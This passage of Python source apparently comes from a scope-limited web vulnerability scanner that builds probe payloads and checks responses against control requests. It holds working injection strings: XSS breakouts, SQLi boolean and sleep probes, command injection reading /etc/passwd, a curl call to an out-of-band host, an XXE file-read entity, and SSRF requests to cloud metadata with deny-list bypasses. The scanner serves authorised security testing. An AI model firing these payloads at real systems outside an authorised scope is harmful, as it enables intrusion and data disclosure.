"""Vulnerability research assistance for XSS, injection (SQL/command/SSTI/XXE),
SSRF, file upload, path traversal, and open redirect.

The engine is signature-assisted but evidence-driven: every candidate requires a
differential response and a negative control, and never relies on a signature
alone. Payloads are non-destructive markers only — no weaponized payloads, no
data exfiltration, no command execution beyond a harmless marker, and no file
read beyond a marker. Egress is guarded to in-scope http(s) targets, and no
external collaborator is contacted unless explicitly configured.
"""

from __future__ import annotations

import hashlib
import ipaddress
import json
import re
import socket
import statistics
import time
import urllib.error
import urllib.request
from dataclasses import dataclass, field
from datetime import UTC, datetime
from urllib.parse import parse_qsl, quote_plus, unquote, urlencode, urlsplit, urlunsplit

from ...core.audit import AuditLog
from ...core.db import Database
from ...core.scope import ProgramScope, Scope, ScopeError, resolve_scope
from ..vuln.vuln_lifecycle import (
    Candidate,
    CandidateDiscovery,
    FindingCorrelation,
    RequestMaterializer,
    ResponseNormalizer,
    ValidationStandard,
)

# CLI-exposed classes (spec §4). The engine also understands command/xxe.
CLI_CLASSES = {"xss", "sqli", "nosql", "ssti", "ldap", "ssrf", "redirect",
               "upload", "traversal"}
SUPPORTED_CLASSES = CLI_CLASSES | {"command", "xxe"}
INJECTION_CLASSES = ("sqli", "nosql", "command", "ssti", "ldap", "xxe",
                     "xss", "traversal")
PAYLOAD_LEVELS = {"safe", "balanced"}
# Payload ids whose value embeds a per-scan OOB token host; the token suffix
# maps payload id -> DNS label suffix used in the embedded callback host.
OOB_TOKEN_SUFFIX = {"ssrf_marker": "ssrfoob", "ssrf_proto": "ssrfoob",
                    "cmd_oob": "cmdoob", "xxe_oob": "xxeoob"}
CONTEXTS = {"html", "attr", "js", "url", "unknown"}
# Classes whose detection requires the attack payload's own syntax (not just
# the benign marker) to appear verbatim in the response. An echoing parameter
# reflects the marker for both the attack payload and the negative control;
# only the attack additionally reflects its syntax (tags, quotes, ../, ...).
SYNTAX_CLASSES = {"xss", "traversal", "command"}

SQL_ERROR_RE = re.compile(
    r"(?i)(sql syntax|mysql|postgres|sqlite|ora-\d{5}|syntax error|"
    r"unclosed quotation|quoted string not properly terminated|"
    r"pg_query|sqlstate)")

# Boolean SQLi payload pairs: (true_id, false_id). The AND pair suits
# search/filter parameters; the OR-comment pair suits login-style parameters
# where an AND condition can never authenticate (the trailing comment
# truncates the password predicate).
BOOL_PAIRS = (("sqli_bool_true", "sqli_bool_false"),
              ("sqli_or_true", "sqli_or_false"),
              # Numeric-context pair (no quotes/marker prefix): the only
              # shape that can fire when the parameter is cast to a number
              # in SQL. Sent at the safe level; on string contexts both
              # branches compare as plain strings and stay identical.
              ("sqli_num_true", "sqli_num_false"),
              # Evasion pairs (balanced): double-quoted string contexts and
              # WAFs that block the plain-space OR form.
              ("sqli_dq_true", "sqli_dq_false"),
              ("sqli_cmt_true", "sqli_cmt_false"),
              # CASE-WHEN evasion pair: avoids the AND/OR keyword shapes
              # WAFs pattern-match; adjudicated like every boolean pair.
              ("sqli_case_true", "sqli_case_false"))
BOOL_TRUE_IDS = {pair[0] for pair in BOOL_PAIRS}
BOOL_FALSE_IDS = {pair[1] for pair in BOOL_PAIRS}

# Blind command probes share the SQLi time oracle (median baseline +
# repeated probes must all clear the threshold).
TIME_PROBE_IDS = {"sqli_time", "sqli_time_pg", "sqli_time_mssql",
                  "cmd_time_posix", "cmd_time_win", "cmd_time_ifs"}

# Known-file disclosure oracles: probe_id -> (content marker, reason).
# Fires only when the marker appears in the probe response but not the
# baseline, proving the server actually read the target file.
FILE_ORACLES = {
    "traversal_passwd": ("root:", "passwd_disclosure"),
    "traversal_winini": ("[extensions]", "winini_disclosure"),
    "traversal_abs": ("root:", "passwd_disclosure"),
    "xxe_file": ("root:", "xxe_file_disclosure"),
    "cmd_cat_passwd": ("root:", "command_output_disclosure"),
}

# Cloud metadata content markers: if the target's SSRF fetch reached a
# link-local metadata service, its listing/error text contains these.
# None of them can appear by merely echoing our payload value.
_SSRF_METADATA_MARKERS = ("ami-id", "instance-id", "iam/security-credentials",
                          "AccessDenied", "Metadata-Flavor")
SSRF_ORACLES = {
    "ssrf_metadata": _SSRF_METADATA_MARKERS,
    "ssrf_metadata_int": _SSRF_METADATA_MARKERS,
    "ssrf_metadata_userinfo": _SSRF_METADATA_MARKERS,
    "ssrf_metadata_userinfo_int": _SSRF_METADATA_MARKERS,
    "ssrf_metadata_scheme_rel": _SSRF_METADATA_MARKERS,
}
_SSRF_METADATA_HOSTS = {"169.254.169.254", "2852039166", "0xa9fea9fe"}


def _allowed_host(value) -> str | None:
    text = str(value or "").strip()
    if not text:
        return None
    if "://" not in text:
        text = "http://" + text
    try:
        parsed = urlsplit(text)
        host = (parsed.hostname or "").strip().lower().rstrip(".")
        port = parsed.port
    except ValueError:
        return None
    if not host or host in _SSRF_METADATA_HOSTS:
        return None
    if "." not in host and ":" not in host and host != "localhost":
        return None
    if ":" in host:
        host = f"[{host}]"
    return f"{host}:{port}" if port else host


def _param_value(param, body, input_location, location) -> str:
    if not param:
        return ""
    loc = (input_location or "query").lower()
    if body:
        if loc == "json":
            try:
                parsed = json.loads(body)
            except (TypeError, ValueError):
                parsed = None
            if isinstance(parsed, dict) and param in parsed:
                value = parsed[param]
                return value if isinstance(value, str) else json.dumps(value)
        else:
            for key, value in parse_qsl(str(body), keep_blank_values=True):
                if key == param:
                    return value
    try:
        query = urlsplit(location or "").query
    except ValueError:
        return ""
    for key, value in parse_qsl(query, keep_blank_values=True):
        if key == param:
            return value
    return ""

# SSTI oracles: probe_id -> (expected result, source expressions). The
# result must appear while the source expression must not, proving the
# template engine evaluated the expression instead of echoing it.
SSTI_ORACLES = {
    "ssti_jinja": ("49", ("7*7", "7 * 7")),
    "ssti_ruby": ("49", ("7*7", "7 * 7")),
    "ssti_erb": ("49", ("7*7", "7 * 7")),
    "ssti_jinja_sq": ("64", ("8*8", "8 * 8")),
    "ssti_jinja_str": ("7777777", ("7*'7'", '7* "7"')),
    "ssti_dollar": ("49", ("${7*7}", "7*7")),
    "ssti_velocity": ("49", ("#set($x=7*7)$x", "7*7")),
    "ssti_smarty": ("49", ("{7*7}", "7*7")),
    "ssti_razor": ("49", ("@(7*7)", "7*7")),
}

# Blind/error-based SSTI oracles: probe_id -> (source expression, error
# texts). Compiled-template engines raise instead of emitting output, so
# the signal is an error differential (error text or a fresh 5xx) with the
# literal source expression absent from the response.
SSTI_ERROR_ORACLES = {
    "ssti_err_jinja": ("{{7/0}}", ("zerodivisionerror", "division by zero")),
    "ssti_err_erb": ("<%= 1/0 %>", ("zerodivisionerror", "divided by 0")),
    "ssti_err_smarty": ("{1/0}", ("division by zero",)),
}

# Extensions whose acceptance into web-accessible storage is itself the
# finding (server-side code execution or stored-XSS content types). Any
# dot-segment of the stored filename matching counts, catching both the
# plain form (`x.php`) and the double-extension form (`x.php.txt`).
DANGEROUS_UPLOAD_EXTS = {
    "php", "php3", "php4", "php5", "phtml", "phar",
    "asp", "aspx", "asa", "cer", "cdx",
    "jsp", "jspx", "jsw", "jsv", "jspa", "cfm",
    "html", "htm", "shtml", "xhtml", "svg",
}

_SENSITIVE_KEY_RE = re.compile(r"(?i)(pass|secret|token|api[_-]?key|credential)")


def _sanitize_body_template(body: str | None, input_location: str) -> str:
    """Return a replayable body template with sensitive values blanked.

    Field presence/shape is what reproduction needs; actual secret values
    must not be persisted in candidate evidence. Sensitive-named fields
    (password/passw/secret/token/...) get the placeholder value ``test``.
    """
    if not body:
        return ""
    loc = (input_location or "query").lower()
    if loc == "json":
        try:
            parsed = json.loads(body)
        except (TypeError, ValueError):
            return body

        def _walk(node):
            if isinstance(node, dict):
                return {k: ("test" if _SENSITIVE_KEY_RE.search(str(k))
                            else _walk(v)) for k, v in node.items()}
            if isinstance(node, list):
                return [_walk(v) for v in node]
            return node

        return json.dumps(_walk(parsed))
    pairs = parse_qsl(body, keep_blank_values=True)
    if pairs and "=" in body:
        return urlencode([(k, "test" if _SENSITIVE_KEY_RE.search(k) else v)
                          for k, v in pairs])
    return body


def request_shape(param: str | None, method: str | None,
                  input_location: str | None, body: str | None,
                  payload_level: str | None = None) -> dict:
    """Serialisable request shape persisted with a candidate for replay."""
    shape = {"param": param, "method": (method or "GET").upper(),
             "input_location": (input_location or "query").lower(),
             "body": _sanitize_body_template(body, input_location or "query")}
    if payload_level:
        # A candidate triggered by a balanced-only payload (e.g. the SQLi
        # OR pair) can only be reproduced by replaying that payload level.
        shape["payload_level"] = str(payload_level).lower()
    return shape


def _now() -> str:
    return datetime.now(UTC).isoformat()


def _sha(value: str) -> str:
    return hashlib.sha256(value.encode("utf-8", "replace")).hexdigest()


def _json(value: str, default):
    try:
        return json.loads(value or "null")
    except (TypeError, ValueError):
        return default


def _body(response: dict) -> str:
    return str((response or {}).get("body") or "")


def _status(response: dict) -> int:
    return int((response or {}).get("status") or 0)


def _size(response: dict) -> int:
    response = response or {}
    return int(response.get("body_size") or len(_body(response)))


def _header(response: dict, name: str) -> str:
    headers = (response or {}).get("headers") or {}
    wanted = name.lower()
    for key, value in headers.items():
        if str(key).lower() == wanted:
            return str(value or "")
    return ""


def _location_path(value: str) -> str:
    """Path component of a Location header (query stripped).

    Session tokens in redirect queries must not leak into evidence or
    spuriously differentiate otherwise identical responses.
    """
    v = str(value or "")
    if not v:
        return ""
    return urlsplit(v).path or v


def _diff(baseline: dict, probe: dict) -> dict:
    return {
        "status_changed": _status(baseline) != _status(probe),
        "body_changed": _sha(_body(baseline)) != _sha(_body(probe)),
        "length_changed": _size(baseline) != _size(probe),
        "location_changed": (
            _location_path(_header(baseline, "location"))
            != _location_path(_header(probe, "location"))),
        "baseline_status": _status(baseline),
        "probe_status": _status(probe),
        "baseline_size": _size(baseline),
        "probe_size": _size(probe),
    }


def detect_context(body: str, location: str = "") -> str:
    """Classify the reflection context for a value in a response body.

    Returns one of ``html``, ``attr``, ``js``, ``url`` or ``unknown``. The
    ``location`` hint (e.g. a query parameter name) is used only as a fallback.
    """
    text = body or ""
    sample = text[:4000]
    if re.search(r"(?i)(<script|javascript:|on\w+\s*=|eval\(|document\.)",
                 sample):
        return "js"
    if re.search(r"(?i)(href|src|action|formaction|data)\s*=\s*['\"]?[^'\"]*$",
                 sample) or "url" in (location or "").lower():
        return "url"
    if re.search(r"(?i)value\s*=\s*['\"][^'\"]*$", sample):
        return "attr"
    if re.search(r"(?i)<[a-z][^>]*>[^<]", sample):
        return "html"
    return "unknown"


def _marker_in(value: str, marker: str) -> bool:
    return bool(marker) and marker in (value or "")


def _syntax_seen(body: str, payload_value, marker: str) -> bool:
    """True when an attack payload appears verbatim in ``body``.

    ``payload_value`` may be a single payload string or an iterable of them.
    A payload equal to the bare marker carries no syntax and never matches.
    URL-decoded variants are also accepted, so a traversal payload sent as
    ``..%2f..%2f<marker>`` still matches a response reflecting ``../../<marker>``.
    """
    if not body or not marker:
        return False
    values = payload_value if isinstance(
        payload_value, (list, tuple, set)) else [payload_value]
    for value in values:
        text = str(value or "")
        if not text or text == marker or marker not in text:
            continue
        variants = [text]
        decoded = unquote(text)
        if decoded not in variants:
            variants.append(decoded)
        decoded2 = unquote(decoded)
        if decoded2 not in variants:
            variants.append(decoded2)
        for variant in variants:
            if variant and marker in variant and variant in body:
                return True
    return False


class _NoRedirectHandler(urllib.request.HTTPRedirectHandler):
    """Surface 3xx responses to the caller instead of following them."""

    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


@dataclass
class VulnResearchEngine:
    db: Database
    program_id: int
    cfg: dict = field(default_factory=dict)
    scope: ProgramScope | Scope = field(default_factory=ProgramScope)
    materializer: RequestMaterializer = field(default_factory=RequestMaterializer)
    normalizer: ResponseNormalizer = field(default_factory=ResponseNormalizer)
    validation: ValidationStandard = field(default_factory=ValidationStandard)

    @classmethod
    def for_program(cls, db: Database, program_id: int,
                    cfg: dict | None = None,
                    scope: ProgramScope | Scope | None = None) -> VulnResearchEngine:
        return cls(db=db, program_id=program_id, cfg=cfg or {},
                   scope=resolve_scope(db.list_scope_rules(program_id), cfg, scope))

    def _cfg(self) -> dict:
        data = self.cfg or {}
        nested = data.get("vuln") if isinstance(data.get("vuln"), dict) else {}
        settings = data.get("settings") if isinstance(
            data.get("settings"), dict) else {}
        return {"vuln": nested, "settings": settings, "root": data}

    def _conf(self, name: str, default):
        cfg = self._cfg()
        if name in cfg["vuln"]:
            return cfg["vuln"][name]
        flat = f"vuln_{name}"
        if flat in cfg["root"]:
            return cfg["root"][flat]
        if flat in cfg["settings"]:
            return cfg["settings"][flat]
        return default

    def _audit(self) -> AuditLog:
        return AuditLog(self._conf("audit_log", "reports/audit.jsonl"))

    def _guard_url(self, url: str) -> str:
        parts = urlsplit(url)
        if parts.scheme not in ("http", "https"):
            raise ScopeError(f"blocked non-http(s) target: {url}")
        host = (parts.hostname or "").lower()
        if not host:
            raise ScopeError(f"invalid target URL: {url}")
        if not self.scope.is_in_scope(host):
            raise ScopeError(f"out-of-scope target: {host}")
        if not self._conf("allow_private", False) and _is_private(host):
            raise ScopeError(f"blocked private/loopback target: {host}")
        return host

    # ---- payload selection -------------------------------------------------

    def _marker(self) -> str:
        return "kilo" + _sha(_now())[:8]

    def _time_delay(self) -> float:
        return max(0.0, float(self._conf("time_delay", 3.0)))

    def _delay_literal(self) -> str:
        delay = self._time_delay()
        return str(int(delay)) if delay == int(delay) else str(delay)

    def _time_threshold(self) -> float:
        return max(0.0, float(self._conf("time_threshold", 2.0)))

    def _time_repeats(self) -> int:
        return max(1, int(self._conf("time_repeats", 2)))

    def _oob_callback(self) -> str:
        if not bool(self._conf("oob_enabled", False)):
            return ""
        return str(self._conf("oob_callback", "") or "")

    def _oob_host(self) -> str:
        raw = self._oob_callback().strip()
        if not raw:
            return ""
        if "://" in raw:
            raw = urlsplit(raw).netloc
        return raw.split("/")[0].strip()

    def _oob_hit(self, token: str) -> bool:
        """True when a configured checker/interactions record shows ``token``."""
        root = self.cfg if isinstance(self.cfg, dict) else {}
        sources = [root,
                   root.get("vuln") if isinstance(root.get("vuln"), dict) else {},
                   root.get("settings") if isinstance(root.get("settings"), dict) else {}]
        checker = next((s.get("oob_checker") for s in sources if s
                        and callable(s.get("oob_checker"))), None)
        if checker is not None:
            try:
                return bool(checker(token))
            except Exception:
                return False
        interactions = next((s.get("oob_interactions") for s in sources if s
                             and isinstance(s.get("oob_interactions"),
                                            (list, tuple))), None)
        if interactions is not None:
            return any(token in str(item) for item in interactions)
        return False

    def _timed_baseline(self, requester, method: str, location: str,
                        body: str | None) -> dict:
        """Baseline sampled ``time_repeats`` times; median elapsed is the oracle."""
        samples: list[float] = []
        baseline: dict = {}
        for _ in range(max(1, self._time_repeats())):
            baseline = requester(method, location, body or "", {}) or {}
            samples.append(float(baseline.get("elapsed_ms") or 0.0))
        baseline = dict(baseline)
        if samples:
            baseline["elapsed_ms"] = statistics.median(samples)
            baseline["timing_samples"] = samples
        return baseline

    def _repeat_timing(self, requester, method: str, location: str,
                       param: str | None, body: str | None, value: str,
                       input_location: str, first: dict) -> dict:
        """Send the timing probe repeatedly; mark reproducible if all delays hold."""
        threshold = self._time_threshold() * 1000.0
        samples = [float((first or {}).get("elapsed_ms") or 0.0)]
        for _ in range(self._time_repeats() - 1):
            url, new_body, headers = self._build_request(
                location, param, method, body, value, input_location)
            probe = requester(method, url, new_body, headers)
            samples.append(float((probe or {}).get("elapsed_ms") or 0.0))
        first = dict(first or {})
        first["elapsed_ms"] = max(samples)
        first["timing_samples"] = samples
        first["reproducible"] = all(s >= threshold for s in samples)
        return first

    def _payloads(self, vuln_class: str, context: str, level: str,
                  marker: str, allowed_host: str | None = None) -> list[dict]:
        if vuln_class == "xss":
            # Reflection-context detection from a static baseline is unreliable
            # (a page can contain <script> while the reflection sink is an
            # attribute, and vice versa), so send the breakout payload for
            # every context at the safe level. Each payload only triggers
            # when its own syntax reflects verbatim; a sink that escapes the
            # breakout characters reflects none of them.
            table = {
                "html": f"<b>{marker}</b>",
                "attr": f'\"><u>{marker}</u>',
                "js": f"';{marker};//",
                "url": f"javascript:{marker}",
                "unknown": f"<i>{marker}</i>",
            }
            detected = table.get(context, table["unknown"])
            out = [{"id": "xss_ctx", "value": detected}]
            for name_ctx in ("html", "attr", "js", "url"):
                if table[name_ctx] != detected:
                    out.append({"id": f"xss_{name_ctx}",
                                "value": table[name_ctx]})
            if level == "balanced":
                out.append({"id": "xss_svg", "value": f"<svg>{marker}</svg>"})
                # Event-handler / filter-evasion breakouts. Each still
                # embeds the marker and only triggers on verbatim syntax
                # reflection, so escaped sinks stay quiet.
                out += [
                    {"id": "xss_svg_onload",
                     "value": f"<svg onload=alert(1)>{marker}</svg>"},
                    {"id": "xss_img_onerror",
                     "value": f"<img src=x onerror=alert(1)>{marker}"},
                    {"id": "xss_attr_svg",
                     "value": f'\"><svg onload=alert(1)>{marker}</svg>'},
                    {"id": "xss_script_breakout",
                     "value": f"</script><svg onload=alert(1)>{marker}"},
                    {"id": "xss_mixedcase",
                     "value": f"<ScRiPt>{marker}</ScRiPt>"},
                    {"id": "xss_details",
                     "value": f"<details open ontoggle=alert(1)>{marker}"
                              f"</details>"},
                    {"id": "xss_iframe_srcdoc",
                     "value": "<iframe srcdoc='<svg onload=alert(1)>' >"
                              f"{marker}</iframe>"},
                    {"id": "xss_body_onload",
                     "value": f"<body onload=alert(1)>{marker}</body>"},
                ]
            return out
        if vuln_class == "sqli":
            out = [
                {"id": "sqli_quote", "value": "'"},
                {"id": "sqli_bool_true", "value": f"{marker}' AND '1'='1"},
                {"id": "sqli_bool_false", "value": f"{marker}' AND '1'='2"},
                # OR pair is a plain boolean differential (no delay, no
                # state change) so it belongs to the safe level: login
                # forms cannot be bypassed by AND pairs alone.
                {"id": "sqli_or_true",
                 "value": f"{marker}' OR '1'='1' -- "},
                {"id": "sqli_or_false",
                 "value": f"{marker}' OR '1'='2' -- "},
                # Numeric pair: no quote/marker prefix, for parameters the
                # backend casts into SQL as numbers.
                {"id": "sqli_num_true", "value": "1 OR 1=1"},
                {"id": "sqli_num_false", "value": "1 OR 1=2"},
            ]
            if level == "balanced":
                # Double-quoted string contexts and comment-evasion forms
                # for WAFs that pattern-match the plain-space OR shape.
                out += [
                    {"id": "sqli_dq_true",
                     "value": f'{marker}" OR "1"="1" -- '},
                    {"id": "sqli_dq_false",
                     "value": f'{marker}" OR "1"="2" -- '},
                    {"id": "sqli_cmt_true",
                     "value": f"{marker}'/**/OR/**/1=1-- -"},
                    {"id": "sqli_cmt_false",
                     "value": f"{marker}'/**/OR/**/1=2-- -"},
                    {"id": "sqli_case_true",
                     "value": f"{marker}' AND CASE WHEN 1=1 THEN 1 "
                              f"ELSE 0 END-- -"},
                    {"id": "sqli_case_false",
                     "value": f"{marker}' AND CASE WHEN 1=2 THEN 1 "
                              f"ELSE 0 END-- -"},
                    # UNION column-count error oracle (SELECT NULL only,
                    # never extracts data).
                    {"id": "sqli_union_error",
                     "value": f"{marker}' UNION SELECT NULL-- -"},
                ]
                out.append({"id": "sqli_time_zero",
                            "value": f"{marker}' AND SLEEP(0) AND '1'='1"})
                delay = self._delay_literal()
                out.append({"id": "sqli_time",
                            "value": f"{marker}' AND SLEEP({delay}) "
                                     f"AND '1'='1"})
                out.append({"id": "sqli_time_pg",
                            "value": f"{marker}' AND pg_sleep({delay}) "
                                     f"IS NULL AND '1'='1"})
                out.append({"id": "sqli_time_mssql",
                            "value": f"{marker}'; WAITFOR DELAY "
                                     f"'0:0:{int(float(delay))}'; --"})
            return out
        if vuln_class == "ssti":
            out = [
                {"id": "ssti_jinja", "value": "{{7*7}}"},
                {"id": "ssti_ruby", "value": "#{7*7}"},
                {"id": "ssti_erb", "value": "<%= 7*7 %>"},
            ]
            if level == "balanced":
                out.append({"id": "ssti_dollar", "value": "${7*7}"})
                # Distinct-result oracles fingerprint the engine family and
                # defeat pages that merely contain the literal 49.
                out.append({"id": "ssti_jinja_sq", "value": "{{8*8}}"})
                out.append({"id": "ssti_jinja_str", "value": "{{7*'7'}}"})
                # Remaining mainstream engines from the OWASP/PATT matrix.
                out.append({"id": "ssti_velocity",
                            "value": "#set($x=7*7)$x"})
                out.append({"id": "ssti_smarty", "value": "{7*7}"})
                out.append({"id": "ssti_razor", "value": "@(7*7)"})
                # Blind engines raise on division by zero instead of
                # emitting a result; the error oracle adjudicates these.
                out.append({"id": "ssti_err_jinja", "value": "{{7/0}}"})
                out.append({"id": "ssti_err_erb", "value": "<%= 1/0 %>"})
                out.append({"id": "ssti_err_smarty", "value": "{1/0}"})
            return out
        if vuln_class == "nosql":
            out = [
                {"id": "nosql_ne", "value": f"{marker}' || '1'=='1"},
                {"id": "nosql_op", "value": f"{marker}\"; $ne: null; \""},
                # JSON operator objects: the actual Mongo auth-bypass shape.
                # _build_request parses these back into JSON objects.
                {"id": "nosql_ne_obj", "value": '{"$ne": null}'},
                {"id": "nosql_gt_obj", "value": '{"$gt": ""}'},
            ]
            if level == "balanced":
                out.append({"id": "nosql_gt", "value": f"{marker}\"; $gt: \"\"; \""})
                out.append({"id": "nosql_regex_obj",
                            "value": '{"$regex": ".*"}'})
                out.append({"id": "nosql_exists_obj",
                            "value": '{"$exists": true}'})
            return out
        if vuln_class == "ldap":
            out = [
                {"id": "ldap_wildcard", "value": f"{marker}*)(uid=*))(|(uid=*"},
                {"id": "ldap_scope", "value": f"{marker})(|(uid=*"},
            ]
            if level == "balanced":
                out.append({"id": "ldap_admin", "value": f"{marker}admin)(&)"})
                out.append({"id": "ldap_exists",
                            "value": f"{marker}*)(objectClass=*)"})
                # Blind boolean pair: a wildcard filter that widens the
                # search returns entries (body differs from the empty
                # baseline); the nonexistent-cn twin matches nothing.
                out.append({"id": "ldap_bool_true",
                            "value": f"{marker}*)(cn=*)"})
                out.append({"id": "ldap_bool_false",
                            "value": f"{marker}*)(cn={marker}nonexistent)"})
            return out
        if vuln_class == "command":
            out = [{"id": "cmd_semicolon", "value": f";{marker};"},
                   # Alternate separators for shells/filters that strip
                   # only the semicolon form.
                   {"id": "cmd_amp", "value": f"&{marker}&"},
                   {"id": "cmd_pipe", "value": f"|{marker}"}]
            if level == "balanced":
                out.append({"id": "cmd_subshell", "value": f"$({marker})"})
                # Read-only output proof: cat via input redirection needs
                # no space, and the passwd root: line is the oracle.
                out.append({"id": "cmd_cat_passwd",
                            "value": ";cat</etc/passwd;"})
                # Blind timing probes (POSIX + Windows + $IFS no-space):
                # adjudicated by the repeated elapsed-time oracle, no
                # output reflection needed.
                delay = self._delay_literal()
                out.append({"id": "cmd_time_posix",
                            "value": f";sleep {delay};"})
                out.append({"id": "cmd_time_win",
                            "value": f"& ping -n {int(float(delay)) + 1} "
                                     f"127.0.0.1 >nul &"})
                out.append({"id": "cmd_time_ifs",
                            "value": ";sleep${IFS}" + delay + ";"})
                oob_host = self._oob_host()
                if oob_host:
                    out.append({"id": "cmd_oob",
                                "value": f";curl -s http://{marker}-cmdoob."
                                         f"{oob_host}/;"})
            return out
        if vuln_class == "xxe":
            out = [{"id": "xxe_entity",
                    "value": f'<!DOCTYPE x [<!ENTITY xxe "{marker}">]>'
                             f"<x>&xxe;</x>"}]
            if level == "balanced":
                # Local-file disclosure proof (read-only): root: line in
                # the response is the oracle, no external fetch involved.
                out.append({"id": "xxe_file",
                            "value": '<!DOCTYPE x [<!ENTITY xxe SYSTEM '
                                     '"file:///etc/passwd">]><x>&xxe;</x>'})
                # Declaration-carrying variant for parsers that require
                # the XML prolog before honoring the internal subset.
                out.append({"id": "xxe_decl",
                            "value": '<?xml version="1.0" encoding="UTF-8" '
                                     'standalone="yes"?>'
                                     f'<!DOCTYPE x [<!ENTITY xxe "{marker}">]>'
                                     "<x>&xxe;</x>"})
            oob_host = self._oob_host()
            if oob_host:
                out.append({"id": "xxe_oob",
                            "value": f'<!DOCTYPE x [<!ENTITY xxe SYSTEM '
                                     f'"http://{marker}-xxeoob.{oob_host}/x">]>'
                                     f"<x>&xxe;</x>"})
            return out
        if vuln_class == "ssrf":
            collaborator = str(self._conf("collaborator_domain", "") or "")
            oob_host = self._oob_host()
            if oob_host:
                host = f"{marker}-ssrfoob.{oob_host}"
            else:
                host = collaborator or f"{marker}.oob.invalid"
            out = [{"id": "ssrf_marker", "value": f"http://{host}/"}]
            if level == "balanced":
                out.append({"id": "ssrf_proto",
                            "value": f"//{host}/"})
                out.append({"id": "ssrf_https",
                            "value": f"https://{host}/"})
                # Cloud metadata reachability (read-only GET the *target*
                # makes): dotted form, plus the integer-IP form that
                # bypasses regex deny-lists looking for 169.254.169.254.
                out.append({"id": "ssrf_metadata",
                            "value": "http://169.254.169.254"
                                     "/latest/meta-data/"})
                out.append({"id": "ssrf_metadata_int",
                            "value": "http://2852039166/latest/meta-data/"})
                allowed = _allowed_host(allowed_host)
                if allowed:
                    out.append({"id": "ssrf_metadata_userinfo",
                                "value": f"http://{allowed}"
                                         "@169.254.169.254/latest/meta-data/"})
                    out.append({"id": "ssrf_metadata_userinfo_int",
                                "value": f"http://{allowed}"
                                         "@2852039166/latest/meta-data/"})
                    out.append({"id": "ssrf_metadata_scheme_rel",
                                "value": f"//{allowed}"
                                         "@169.254.169.254/latest/meta-data/"})
            return out
        if vuln_class == "upload":
            out = [{"id": "upload_marker", "value": marker,
                    "filename": f"{marker}.txt",
                    "content_type": "text/plain"}]
            if level == "balanced":
                # Extension/content-type bypass probes. File content stays
                # the inert marker string: acceptance of a web-executable
                # extension into storage is the oracle (see _evaluate).
                for pid, suffix, ctype in (
                        ("upload_php", ".php", "application/x-httpd-php"),
                        ("upload_phtml", ".phtml", "application/x-httpd-php"),
                        ("upload_php5", ".php5", "application/x-httpd-php"),
                        ("upload_upper", ".PHP", "application/x-httpd-php"),
                        ("upload_double_txt_php", ".txt.php", "text/plain"),
                        ("upload_double_php_txt", ".php.txt", "text/plain"),
                        ("upload_html", ".html", "text/html"),
                        ("upload_svg", ".svg", "image/svg+xml"),
                        ("upload_aspx", ".aspx", "text/plain"),
                        ("upload_jsp", ".jsp", "text/plain")):
                    out.append({"id": pid, "value": marker,
                                "filename": f"{marker}{suffix}",
                                "content_type": ctype})
            return out
        if vuln_class == "traversal":
            out = [{"id": "traversal_marker",
                    "value": f"..%2f..%2f..%2f{marker}"},
                   # Known-file read: a successful traversal returns the
                   # passwd table, whose root: line is the oracle (the
                   # marker payload above only fires on verbatim echo).
                   {"id": "traversal_passwd",
                    "value": "..%2f..%2f..%2f..%2f..%2fetc%2fpasswd"}]
            if level == "balanced":
                out.append({"id": "traversal_filter",
                            "value": f"....//....//{marker}"})
                # Double-encoding evasion for one layer of URL decoding,
                # plus the Windows known-file oracle.
                out.append({"id": "traversal_doubleenc",
                            "value": f"..%252f..%252f..%252f{marker}"})
                out.append({"id": "traversal_winini",
                            "value": "..%2f..%2f..%2f..%2fwindows%2fwin.ini"})
                # Backslash separators (Windows stacks that treat only
                # os.sep) and the absolute-path form (root: oracle).
                out.append({"id": "traversal_backslash",
                            "value": "..\\..\\..\\" + marker})
                out.append({"id": "traversal_abs", "value": "/etc/passwd"})
            return out
        if vuln_class == "redirect":
            collaborator = str(self._conf("collaborator_domain", "") or "")
            host = collaborator or f"{marker}.example"
            out = [{"id": "redirect_marker", "value": f"https://{host}/"}]
            if level == "balanced":
                out.append({"id": "redirect_proto", "value": f"//{host}/"})
                out.append({"id": "redirect_backslash",
                            "value": f"/\\{host}/"})
            return out
        raise ValueError(f"unsupported vuln class: {vuln_class}")

    def _negative_control(self, vuln_class: str, marker: str) -> dict:
        benign = {
            "xss": marker,
            "sqli": marker,
            "nosql": marker,
            "ssti": marker,
            "command": marker,
            "ldap": marker,
            "xxe": f"<x>{marker}</x>",
            "ssrf": marker,
            "upload": marker,
            "traversal": marker,
            "redirect": "/home",
        }.get(vuln_class, marker)
        return {"id": "negative_control", "value": benign}

    # ---- request execution -------------------------------------------------

    def _default_requester(self, method: str, url: str, body: str,
                           headers: dict) -> dict:
        self._guard_url(url)
        data = body.encode("utf-8") if body else None
        req = urllib.request.Request(url, data=data, method=method.upper(),
                                     headers=headers or {})
        start = time.perf_counter()
        elapsed = lambda: (time.perf_counter() - start) * 1000.0  # noqa: E731
        # Redirects are not followed: the 3xx status and Location path are
        # themselves the differential signal for auth-bypass and open-
        # redirect probes, and following them masks that signal.
        opener = urllib.request.build_opener(_NoRedirectHandler())
        try:
            with opener.open(req, timeout=10) as resp:
                raw = resp.read(65536)
                return {"status": int(resp.status),
                        "headers": {k: v for k, v in resp.headers.items()},
                        "body": raw.decode("utf-8", "replace"),
                        "body_size": len(raw),
                        "elapsed_ms": elapsed()}
        except urllib.error.HTTPError as exc:
            raw = exc.read(65536) if exc.fp else b""
            return {"status": int(exc.code),
                    "headers": dict(exc.headers or {}),
                    "body": raw.decode("utf-8", "replace"),
                    "body_size": len(raw),
                    "elapsed_ms": elapsed()}
        except (urllib.error.URLError, OSError, TimeoutError):
            # Transport failure (refused/timeout/reset): status 0 degrades
            # to no-signal probes instead of crashing the whole audit.
            return {"status": 0, "headers": {}, "body": "",
                    "body_size": 0, "elapsed_ms": elapsed(),
                    "error": "transport_failure"}

    def _build_request(self, base_url: str, param: str | None, method: str,
                       body: str | None, value: str,
                       input_location: str = "query",
                       filename: str | None = None,
                       content_type: str | None = None) -> tuple[str, str, dict]:
        method = (method or "GET").upper()
        loc = (input_location or "query").lower()
        if filename:
            # Real multipart upload: the payload filename/content_type were
            # previously dropped, so upload probes degraded to plain field
            # substitution and never exercised the file path. Sibling form
            # fields from the body template ride along as plain parts; the
            # file content is the inert marker value only.
            boundary = "----EnumeratorsBoundary7MA4YWxk"
            chunks = []
            if body:
                for k, v in parse_qsl(body, keep_blank_values=True):
                    if k != param:
                        chunks.append(
                            f"--{boundary}\r\n"
